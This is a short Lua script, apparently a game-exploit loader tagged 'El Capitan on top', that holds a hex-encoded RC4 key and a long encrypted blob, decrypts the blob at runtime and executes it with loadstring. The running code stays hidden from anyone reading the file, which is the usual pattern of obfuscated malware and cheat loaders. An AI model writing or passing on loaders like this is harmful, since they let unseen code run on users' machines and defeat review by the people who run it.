--[[ ⚓ El Capitan on top ]]
local k="a86548a4ca25ecbcfe462eb326ad917a50bd6b4519f9760c65c6502cead81b15"
local d="614dfde92d6a1e9e869257110b79eb40aabc3b1e2abb407abc00ab5795b317566aafa64743465df4f62acf613dce22b2e5cf2b418241ef860bf7679b81d7d92ace2d046dd5e489ff2dc956e8438c22825ecfdc6b7f0c171a0f0a3b451708c22e74b21a95163846cb5d4af0bb03805c7af4df645dc8480f80d9569ce2178850b14f2d08a12946d4945808852aa9ce70db98b09def58edfc9ad5227c7ebac73a76f8cc869c76a68230eb342fed392e8ba8ea5ed65a6b0b97f225e86c05eb9b8825bb2a67516202187d2f4d97036b59b2c60f2fe5a5f8e2e35e83c3c2b3e5b5dfa1f90d0e1fee61ece05582cd2cd3c5065809d8669594f13ff54833075fb65c9d55a84662e0ae4e5c6f8748cb61c7b9c69597a87c838d8df27efed241ab031a8f3d39397b1774a3c838bfa42108e081afc61b6e80af8c46dd97ca203f35f6f58cc75601e85f9e8951e584353607672b05185890e879ed29b705349e4e49f9ba430955282171f741ed93aa4f3988795c35b677de0db079d2410f7cae231c71ef99671983bfeeb628ce57657f8777b8cb879677c1babe2c575c2e110ebdced17db5787dd6a1f3dddb3512f26d51f59ad3254429886d881de339e6c617f0a5ae6ae174a5248d7321cd86806986868c8b62e9d230206a18a0881516da7e10d3b14800c762da90658b7a2814d34d9a74e4ad08180125574a0bfe14604f89c20e8c58"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
